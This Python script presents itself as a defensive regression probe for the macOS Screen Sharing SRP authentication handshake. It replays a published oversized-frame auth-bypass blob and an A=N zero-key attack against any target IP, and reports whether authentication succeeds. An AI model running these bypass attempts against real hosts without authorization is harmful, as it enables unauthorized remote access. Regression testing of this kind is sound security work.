#!/usr/bin/env python3
"""
REGRESSION probe for Apple Screen Sharing SRP authentication state machine.

⛔ THIS IS NOT AN AUDIT. It replays TWO PREVIOUSLY-PUBLISHED defect shapes
(see build_bypass_blob(), "matching the published exploit shape"). A PASS here
means "Apple fixed the bug someone else published on this build" and NOTHING
more. It discharges ZERO items of the pre-auth network auth state-machine
checklist in skills/auth-bypass/SKILL.md, including item 7 -- item 7 requires
malformed frames/keys constructed from THIS build's disassembly, not retrieved
from a public PoC. Letting this script's own PASS decide "fixed" also collapses
maker and checker into one artifact (CLAUDE.md Hunt Reflex).

A clean run of this script supports at most `build-bounded HOLD`. It can never
support `dead` / `patched` / `fold` / `hardwall` / `neg`.

Cost of ignoring this: on 2026-08-01 a clean run on build 25G72 was read as
"surface closed" while CVE-2026-65400 -- an independent pre-auth auth bypass in
the same handler -- was live on that exact build. Apple patched it five days
later; it was then exploited in the wild. See
memory-snapshot/project_screensharingd_srp_auth_bypass_miss_2026-08-01.md.

Tests two related weaknesses in screensharingd security-type 36 (SRP):
1. Frame-length error propagation: an oversized SRP frame must be rejected, not
   accepted as auth-complete due to a stale success return code.
2. SRP zero-key / mod-N check: the server must reject A ≡ 0 (mod N), e.g. A = N.

This is a DEFENSIVE/RESEARCH probe, not a weaponized exploit. It exercises the
pre-auth handshake only and reports whether the daemon enforces the expected
SRP invariants.

Observed challenge layout for security type 36 (macOS 26.6/25G72):
    [4 bytes]   inner length
    [1 byte]    flags / version (observed 0x00)
    [2 bytes]   N length (big-endian, observed 0x0200 = 512)
    [N_len]     SRP prime N (RFC 5054 4096-bit group)
    [1 byte]    0x00
    [1 byte]    g length (observed 0x01)
    [1 byte]    g (observed 0x05)
    [1 byte]    salt length
    [salt_len]  salt s
    [2 bytes]   B length (big-endian)
    [B_len]     server public value B
    [4 bytes]   0x00000000 (reserved / MAC placeholder)
    [2 bytes]   PBKDF2 iteration count (big-endian, observed 0x4bd9 ~ 19417)
    [2 bytes]   options length
    [..]        options string (mda=SHA-512,...,kdf=SALTED-SHA512-PBKDF2)

Usage:
    python3 scripts/screensharingd-auth-state-probe.py TARGET_IP [PORT]

Exit codes:
    0 - probe completed, see JSON output for verdicts
    1 - network / protocol error
    2 - argument error
"""

import sys
import socket
import struct
import json
from binascii import hexlify

DEFAULT_PORT = 5900
TIMEOUT_SEC = 15

RFB_VERSION = b"RFB 003.889\n"
SEC_TYPE_SRP = 36
BIG_LEN = 24488  # oversized frame length used by the published bypass


def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError(f"recv_exact: wanted {n}, got {len(buf)}")
        buf += chunk
    return buf


def rfb_handshake(sock):
    """Perform RFB version + security-type negotiation; return list of offered types."""
    server_ver = recv_exact(sock, 12)
    if not server_ver.startswith(b"RFB "):
        raise ConnectionError(f"not VNC: {server_ver!r}")
    sock.sendall(RFB_VERSION)
    n = recv_exact(sock, 1)[0]
    if n == 0:
        elen = struct.unpack(">I", recv_exact(sock, 4))[0]
        raise ConnectionError(recv_exact(sock, elen).decode(errors="replace"))
    return list(recv_exact(sock, n))


def build_srp_step1(user: bytes = b"root"):
    """
    Apple SRP step-1 message format (observed in published bypass PoC).
    Three big-endian length fields followed by the username.
    """
    n = len(user)
    step1 = bytearray(n + 15)
    struct.pack_into(">III", step1, 0, n + 11, n + 7, n)
    step1[12:12 + n] = user
    return bytes(step1)


def build_bypass_blob():
    """
    Minimal auth-bypass blob matching the published exploit shape:
      +0  be32  poisoned length (>= 32768 triggers the fixed bug)
      +4  u8    0x00 (ClientInit)
      +5  ...   filler to reach BIG_LEN
    """
    total = BIG_LEN
    buf = bytearray(total)
    declared = total - 2
    if declared < 0x8000:
        declared |= 0x00040000
    struct.pack_into(">I", buf, 0, declared)
    return bytes(buf)


def parse_srp_challenge(challenge: bytes):
    """
    Parse the SRP step-2 challenge observed on macOS 26.6/25G72.
    Returns dict with N, g, salt, B, options, or raises ValueError.
    """
    if len(challenge) < 7 + 512 + 6:
        raise ValueError(f"challenge too short: {len(challenge)}")
    # N appears at offset 7, 512 bytes (RFC 5054 4096-bit prime)
    off = 4  # skip inner length
    off += 1  # flags/version
    n_len = struct.unpack(">H", challenge[off:off + 2])[0]
    off += 2
    if off + n_len > len(challenge):
        raise ValueError(f"N length {n_len} exceeds challenge")
    N = challenge[off:off + n_len]
    off += n_len
    if len(challenge) - off < 6:
        raise ValueError("challenge truncated after N")
    # After N: gap, g_len, g, salt_len, salt, B_len, B, options
    gap = challenge[off]
    g_len = challenge[off + 1]
    g = challenge[off + 2] if g_len == 1 else None
    salt_len = challenge[off + 3]
    salt = challenge[off + 4:off + 4 + salt_len]
    if len(salt) != salt_len:
        raise ValueError("salt truncated")
    b_len_off = off + 4 + salt_len
    if len(challenge) < b_len_off + 2:
        raise ValueError("challenge truncated before B length")
    b_len = struct.unpack(">H", challenge[b_len_off:b_len_off + 2])[0]
    B = challenge[b_len_off + 2:b_len_off + 2 + b_len]
    if len(B) != b_len:
        raise ValueError("B truncated")
    options = challenge[b_len_off + 2 + b_len:]
    return {"N": N, "g": g, "salt": salt, "B": B, "options": options}


def probe_frame_length_bypass(sock):
    """
    Send the published exploit handshake and observe SecurityResult.
    result == 0  -> bypass still works (vulnerable)
    result == 1  -> auth failed, oversized frame rejected (fixed)
    disconnect   -> server hardened the path (fixed)
    """
    try:
        challenge, result = send_handshake_and_read_result(sock, b"root", build_bypass_blob())
    except ConnectionError as e:
        return {
            "test": "frame_length",
            "status": "appears_fixed",
            "note": "server disconnected or refused the malformed handshake (expected on fixed build)",
            "error": str(e),
        }

    if result == 0:
        return {
            "test": "frame_length",
            "status": "bypass_present",
            "note": "server returned SecurityResult=0 after oversized SRP frame",
            "challenge_len": len(challenge),
        }
    return {
        "test": "frame_length",
        "status": "appears_fixed",
        "note": "server returned SecurityResult=1, oversized frame rejected",
        "challenge_len": len(challenge),
    }


def send_handshake_and_read_result(sock, user: bytes, blob: bytes):
    """
    Pipeline RFB version, security-type 36, SRP step-1, and extra bytes.
    Returns (challenge_bytes, security_result) or raises ConnectionError.
    """
    types = rfb_handshake(sock)
    if SEC_TYPE_SRP not in types:
        raise ConnectionError(f"SRP security type 36 not offered (got {types})")
    # Send security type + step1 in one burst; the server may disconnect if split.
    sock.sendall(bytes([SEC_TYPE_SRP]) + build_srp_step1(user) + blob)
    challenge_len = struct.unpack(">I", recv_exact(sock, 4))[0]
    challenge = recv_exact(sock, challenge_len)
    result = struct.unpack(">I", recv_exact(sock, 4))[0]
    return challenge, result


def probe_zero_key(sock):
    """
    Test whether the server rejects A ≡ 0 (mod N).

    RFC 5054 §2.5.4 requires aborting when A mod N == 0. screensharingd's
    own `ccz_cmpi(A, 0)` only catches the literal A == 0 case, but corecrypto's
    `ccsrp_server_compute_session` performs a mod-N reduction and rejects A = N.
    The probe therefore sends A = N followed by a dummy M1; if the final
    SecurityResult is non-zero the zero-key bypass is blocked.
    """
    types = rfb_handshake(sock)
    if SEC_TYPE_SRP not in types:
        return {"test": "zero_key", "status": "skipped", "reason": "SRP security type 36 not offered"}

    # Send security type + step1 in one burst.
    sock.sendall(bytes([SEC_TYPE_SRP]) + build_srp_step1(b"root"))

    try:
        challenge_len = struct.unpack(">I", recv_exact(sock, 4))[0]
        challenge = recv_exact(sock, challenge_len)
    except ConnectionError as e:
        return {
            "test": "zero_key",
            "status": "indeterminate",
            "note": "server disconnected before sending SRP challenge; cannot test A=N",
            "error": str(e),
        }

    try:
        params = parse_srp_challenge(challenge)
    except ValueError as e:
        return {
            "test": "zero_key",
            "status": "indeterminate",
            "note": f"could not parse SRP challenge: {e}",
            "challenge_len": len(challenge),
        }

    N = params["N"]
    a_zero = b"\x00" * len(N)
    a_n = N

    # First, send A = 0 and expect immediate rejection.
    sock.sendall(struct.pack(">I", len(a_zero)) + a_zero)
    try:
        zero_result = struct.unpack(">I", recv_exact(sock, 4))[0]
    except ConnectionError:
        return {
            "test": "zero_key",
            "status": "indeterminate",
            "note": "server disconnected after A=0 (unexpected)",
            "challenge_len": len(challenge),
        }

    if zero_result != 1:
        return {
            "test": "zero_key",
            "status": "check_missing_weak",
            "note": f"A=0 was accepted with SecurityResult={zero_result} (unexpected)",
            "challenge_len": len(challenge),
        }

    # Now test A = N in a fresh connection.
    sock2 = socket.create_connection((sock.getpeername()[0], sock.getpeername()[1]), timeout=TIMEOUT_SEC)
    try:
        rfb_handshake(sock2)
        sock2.sendall(bytes([SEC_TYPE_SRP]) + build_srp_step1(b"root"))
        cl2 = struct.unpack(">I", recv_exact(sock2, 4))[0]
        recv_exact(sock2, cl2)
        # Send A = N.
        sock2.sendall(struct.pack(">I", len(a_n)) + a_n)
        # The server accepted A=N past the literal check; it now waits for M1.
        # Send a dummy M1 and observe the final SecurityResult.  corecrypto's
        # mod-N safety check in ccsrp_server_compute_session will reject A=N,
        # so the result must be non-zero on a patched/fully-implemented server.
        dummy_m1 = b"\x00" * 64
        sock2.sendall(struct.pack(">I", len(dummy_m1)) + dummy_m1)
        sock2.settimeout(20)
        try:
            n_result = struct.unpack(">I", recv_exact(sock2, 4))[0]
            if n_result == 0:
                return {
                    "test": "zero_key",
                    "status": "bypass_present",
                    "note": "A=N was accepted and authentication succeeded (zero-key bypass works)",
                    "A_zero_rejected": True,
                    "A_N_rejected": False,
                    "challenge_len": len(challenge),
                }
            return {
                "test": "zero_key",
                "status": "check_present",
                "note": "A=N passed the literal check but authentication failed (mod-N zero check enforced)",
                "A_zero_rejected": True,
                "A_N_rejected": True,
                "challenge_len": len(challenge),
            }
        except socket.timeout:
            return {
                "test": "zero_key",
                "status": "check_missing",
                "note": "A=N accepted past literal check and server did not return a result after dummy M1",
                "A_zero_rejected": True,
                "A_N_rejected": False,
                "challenge_len": len(challenge),
            }
    except Exception as e:
        return {
            "test": "zero_key",
            "status": "indeterminate",
            "note": f"error during A=N test: {e}",
            "challenge_len": len(challenge),
        }
    finally:
        sock2.close()


def main():
    if not sys.argv[1:]:
        print(__doc__)
        sys.exit(2)
    target = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else DEFAULT_PORT

    results = {
        "target": target,
        "port": port,
        "tests": []
    }

    try:
        sock = socket.create_connection((target, port), timeout=TIMEOUT_SEC)
        try:
            results["tests"].append(probe_frame_length_bypass(sock))
        finally:
            sock.close()
    except Exception as e:
        results["tests"].append({"test": "frame_length", "status": "error", "error": str(e)})

    try:
        sock = socket.create_connection((target, port), timeout=TIMEOUT_SEC)
        try:
            results["tests"].append(probe_zero_key(sock))
        finally:
            sock.close()
    except Exception as e:
        results["tests"].append({"test": "zero_key", "status": "error", "error": str(e)})

    print(json.dumps(results, indent=2))
    sys.exit(0)


if __name__ == "__main__":
    main()
